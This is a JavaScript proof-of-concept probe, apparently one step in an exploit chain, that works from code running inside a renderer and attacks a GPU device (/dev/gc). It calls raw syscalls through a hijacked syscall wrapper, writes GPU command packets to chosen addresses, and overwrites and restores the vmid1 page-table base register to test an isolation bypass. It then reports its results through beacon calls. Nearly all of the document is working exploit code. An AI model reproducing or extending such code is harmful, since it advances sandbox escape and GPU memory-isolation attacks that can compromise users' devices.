// probe565 — readback-only diagnosis of the vmid1 bootstrap (no submit).
//
// probe564 proved: submit accepted (sub=0), but the vmid1 IB did not execute
// (post=0xff00000, exec=0) and the renderer then crashed.  Two causes remain:
//   (a) the IB page at 0xf800145000 was never written (frame staging), or
//   (b) the clone write to the vmid1 PT base 0x28ed was filtered/not committed.
// This probe reads both back through vmid0 and the proven COPY_DATA path.
//
// R0 open
// R1-R6  place IB dwords at 0xf800145000 (WRITE_DATA dst_sel=2, FR/RD/CL)
// R7/R8  COPY_DATA src_sel=2 read 0xf800145000 -> 0x226e, capture dword0
// R9     write 0x64de0005 to scratch 0xf800146000
// R10    COPY scratch -> 0x28ed
// R11/R12 COPY 0x28ed -> 0x226e (reg->reg), capture
// R13    write 5 to scratch
// R14    COPY scratch -> 0x28ed (restore original vmid1 PT base)
// R15    verdict
const READ = 0x40108129, FRAME = 0xc0488131, CLOSE = 0xc0088133;
const IB_LO = 0x00145000, IB_HI = 0x000000f8;
const SCR_LO = 0x00146000, SCR_HI = 0x000000f8;
const IB = [0xc0044000, 0x00100002, SCR_LO, SCR_HI, 0x0000226e, 0x00000000];
globalThis.POC_ROUNDS = 16;

let P = 0, F = 0, C = 0, ro = 0, fd = -1;
let ib0 = -1, pt = -1;

function zero(F) { for (let i = 0; i < 72; i++) write8(F + i, 0); }
function wrframe(value, lo, hi) {
  zero(F);
  write32(F + 0x30, 0x80000000); write32(F + 0x34, 0x80000000);
  write32(F + 0x38, 0xc0001000); write32(F + 0x3c, 0);
  write32(F + 0x04, 0xc0033700); write32(F + 0x08, 0x00000200);
  write32(F + 0x0c, lo); write32(F + 0x10, hi); write32(F + 0x14, value);
  write32(F + 0x18, 0xc0001000); write32(F + 0x1c, 0);
}
function copyreg(lo, hi, dst) {
  zero(F);
  write32(F + 0x30, 0x80000000); write32(F + 0x34, 0x80000000); write32(F + 0x38, 0xc0011000);
  write32(F + 0x04, 0x80000000);
  write32(F + 0x08, 0xc0044000); write32(F + 0x0c, 0x00100002);
  write32(F + 0x10, lo); write32(F + 0x14, hi); write32(F + 0x18, dst);
  write32(F + 0x1c, 0);
}
function copyrr(src, dst) {
  zero(F);
  write32(F + 0x30, 0x80000000); write32(F + 0x34, 0x80000000); write32(F + 0x38, 0xc0011000);
  write32(F + 0x04, 0x80000000);
  write32(F + 0x08, 0xc0044000); write32(F + 0x0c, 0x00000000);
  write32(F + 0x10, src); write32(F + 0x14, 0); write32(F + 0x18, dst);
  write32(F + 0x1c, 0);
}
function poc_prepare() {
  const s = '/dev/gc'; P = malloc(8);
  for (let i = 0; i < s.length; i++) write8(P + i, s.charCodeAt(i)); write8(P + s.length, 0);
  F = malloc(72); C = malloc(8); ro = malloc(16);
  for (let i = 0; i < 8; i++) write8(C + i, 0);
  globalThis.PROBE_OUTPUTS = [];
}
function u64(a) { const b = native_context.stage.backing; return BigInt(stage_view.getUint32(a - b, true)) | (BigInt(stage_view.getUint32(a - b + 4, true)) << 32n); }
function oracle() { return Number((u64(ro) >> 8n) & 0xffffffffn) >>> 0; }
function poc_run() {
  const t = native_context.targets, R = globalThis.POC_ROUND;
  const FR = (tag) => ({ rax: 54, address: t.syscall_wrapper, args: [fd, FRAME, F], tag: tag });
  const RD = (tag) => ({ rax: 54, address: t.syscall_wrapper, args: [fd, READ, ro], tag: tag });
  const CL = (tag) => ({ rax: 54, address: t.syscall_wrapper, args: [fd, CLOSE, C], tag: tag });
  const ER = { address: t.errno_fn, args: [], tag: 'errno' };
  if (R === 0) return [{ rax: 5, address: t.syscall_wrapper, args: [P, 2], tag: 'open' }, ER];
  if (R >= 1 && R <= 6) { const i = R - 1; wrframe(IB[i], IB_LO + i * 4, IB_HI); return [FR('w' + i), RD('q' + i), CL('x' + i), ER]; }
  if (R === 7) { copyreg(IB_LO, IB_HI, 0x226e); return [FR('rd'), RD('r7'), CL('c7'), ER]; }
  if (R === 8) return [RD('r8'), ER];
  if (R === 9) { wrframe(0x64de0005, SCR_LO, SCR_HI); return [FR('v1'), RD('q9'), CL('y9'), ER]; }
  if (R === 10) { copyreg(SCR_LO, SCR_HI, 0x28ed); return [FR('pt'), RD('q10'), CL('z10'), ER]; }
  if (R === 11) { copyrr(0x28ed, 0x226e); return [FR('cp'), RD('q11'), CL('z11'), ER]; }
  if (R === 12) return [RD('r12'), ER];
  if (R === 13) { wrframe(5, SCR_LO, SCR_HI); return [FR('v5'), RD('q13'), CL('y13'), ER]; }
  if (R === 14) { copyreg(SCR_LO, SCR_HI, 0x28ed); return [FR('rst'), RD('q14'), CL('z14'), ER]; }
  return [ER];
}
function poc_done() {
  const v = globalThis.POC_PREV, R = globalThis.POC_ROUND;
  const n = (x) => (x === null || x === undefined ? -2 : Number(BigInt.asIntN(64, x)));
  if (R === 0) { fd = n(v[1]); return false; }
  if (R === 8) { ib0 = oracle() >>> 0; beacon('P565I', `ib0=0x${ib0.toString(16)}`); return false; }
  if (R === 12) { pt = oracle() >>> 0; beacon('P565P', `pt=0x${pt.toString(16)}`); return false; }
  if (R === 15) {
    beacon('VERDICT', `P565|ib0=0x${(ib0 >>> 0).toString(16)}|pt=0x${(pt >>> 0).toString(16)}` +
      `|ibok=${ib0 === 0xc0044000 ? 1 : 0}|ptok=${pt === 0x64de0005 ? 1 : 0}`);
    flush_beacons();
    return true;
  }
  return false;
}
function poc_finish() {}
